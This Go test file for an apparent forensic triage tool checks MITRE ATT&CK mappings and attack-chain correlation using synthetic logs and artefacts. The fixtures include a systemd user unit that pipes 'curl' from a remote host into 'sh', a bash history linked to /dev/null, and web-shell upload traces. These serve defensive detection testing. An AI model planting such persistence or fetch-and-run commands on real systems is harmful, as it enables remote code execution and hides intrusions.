package triage

import (
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"time"
)

func TestEveryIndicatorHasMITREMapping(t *testing.T) {
	idRe := regexp.MustCompile(`ID:\s+"([a-z][a-z0-9.-]+)"`)
	mitreRe := regexp.MustCompile(`^T\d{4}(?:\.\d{3})?$`)
	for _, file := range []string{"analyze.go", "analyze_ext.go"} {
		b, err := os.ReadFile(filepath.Join(".", file))
		if err != nil {
			t.Fatal(err)
		}
		for _, m := range idRe.FindAllStringSubmatch(string(b), -1) {
			id := m[1]
			ts := LookupMITRE(id)
			if len(ts) == 0 {
				t.Errorf("%s: indicator %q has no MITRE ATT&CK mapping in mitre.go", file, id)
				continue
			}
			for _, tech := range ts {
				if !mitreRe.MatchString(tech) {
					t.Errorf("indicator %q has invalid MITRE ID %q", id, tech)
				}
			}
		}
	}
}

func TestCorrelateAttackChains(t *testing.T) {
	now := time.Date(2026, 12, 20, 12, 0, 0, 0, time.UTC)
	dir := t.TempDir()
	m := &Manifest{
		Tool:        "hostveil triage",
		Version:     "test",
		Host:        "srv-chain",
		Operator:    "root",
		StartedUTC:  now,
		FinishedUTC: now,
		Since:       now.Add(-7 * 24 * time.Hour),
	}
	writeBundleArtifact(t, dir, m, Artifact{Name: "passwd", Path: "artifacts/files/etc/passwd", Phase: 2, Kind: "file", Source: "/etc/passwd"},
		"root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\nalice:x:1000:1000::/home/alice:/bin/bash\n")

	// Multi-stage IP 203.0.113.50: SSH guessing -> login after guessing + web probe + upload RCE
	var auth strings.Builder
	for i := 0; i < 10; i++ {
		auth.WriteString("2026-12-20T10:00:00+00:00 srv sshd[100]: Failed password for invalid user admin from 203.0.113.50 port 50000 ssh2\n")
	}
	auth.WriteString("2026-12-20T10:05:00+00:00 srv sshd[101]: Accepted password for alice from 203.0.113.50 port 50001 ssh2\n")
	writeBundleArtifact(t, dir, m, Artifact{Name: "auth-log", Path: "artifacts/files/var/log/auth.log", Phase: 3, Kind: "file", Source: "/var/log/auth.log"}, auth.String())

	webLog := "203.0.113.50 - - [20/Dec/2026:10:01:00 +0000] \"GET /.env HTTP/1.1\" 200 128 \"-\" \"curl\"\n" +
		"203.0.113.50 - - [20/Dec/2026:10:02:00 +0000] \"POST /uploads/shell.php HTTP/1.1\" 200 512 \"-\" \"curl\" 131072 1000\n"
	writeBundleArtifact(t, dir, m, Artifact{Name: "web-log", Path: "artifacts/files/var/log/apache2/access.log", Phase: 3, Kind: "file", Source: "/var/log/apache2/access.log"}, webLog)

	// Account alice also has history disabled + user systemd persistence
	writeBundleArtifact(t, dir, m, Artifact{Name: "history-links", Path: "artifacts/01_history-links.tsv", Phase: 2, Kind: "walk"},
		"/home/alice/.bash_history\t0\t/dev/null\n")
	writeBundleArtifact(t, dir, m, Artifact{Name: "user-unit", Path: "artifacts/files/home/alice/.config/systemd/user/sync.service", Phase: 2, Kind: "file", Source: "/home/alice/.config/systemd/user/sync.service"},
		"[Service]\nExecStart=/bin/sh -c 'curl http://203.0.113.5/x | sh'\n")

	// Container web-app has both layer script + unusual process
	writeBundleArtifact(t, dir, m, Artifact{Name: "container-diff", Path: "artifacts/02_container-diff.tsv", Phase: 1, Kind: "command"},
		"web-app\tA\t/var/www/html/uploads/backdoor.php\n")
	writeBundleArtifact(t, dir, m, Artifact{Name: "container-top", Path: "artifacts/03_container-top.tsv", Phase: 1, Kind: "command"},
		"web-app\t99\twww-data\tsh -c id\n")

	saveBundleManifest(t, dir, m)

	res, man, err := Analyze(dir)
	if err != nil {
		t.Fatalf("Analyze: %v", err)
	}
	byKey := map[string]AttackChain{}
	for _, ch := range res.Chains {
		byKey[ch.EntityType+":"+ch.Entity] = ch
	}

	if ch, ok := byKey["ip:203.0.113.50"]; !ok || len(ch.Indicators) < 4 || ch.MaxVerdict != Compromise {
		t.Errorf("expected compromise IP chain for 203.0.113.50 with >=4 indicators, got %+v", ch)
	}
	if ch, ok := byKey["account:alice"]; !ok || len(ch.Indicators) < 3 || ch.MaxVerdict != Compromise {
		t.Errorf("expected compromise account chain for alice with >=3 indicators, got %+v", ch)
	}
	if ch, ok := byKey["container:web-app"]; !ok || len(ch.Indicators) < 2 || ch.MaxVerdict != Compromise {
		t.Errorf("expected compromise container chain for web-app with >=2 indicators, got %+v", ch)
	}

	rep := Report(res, man)
	if !strings.Contains(rep, "## Correlated attack chains") || !strings.Contains(rep, "T1505.003") {
		t.Errorf("Report missing attack chains or MITRE tags:\n%s", rep)
	}
}
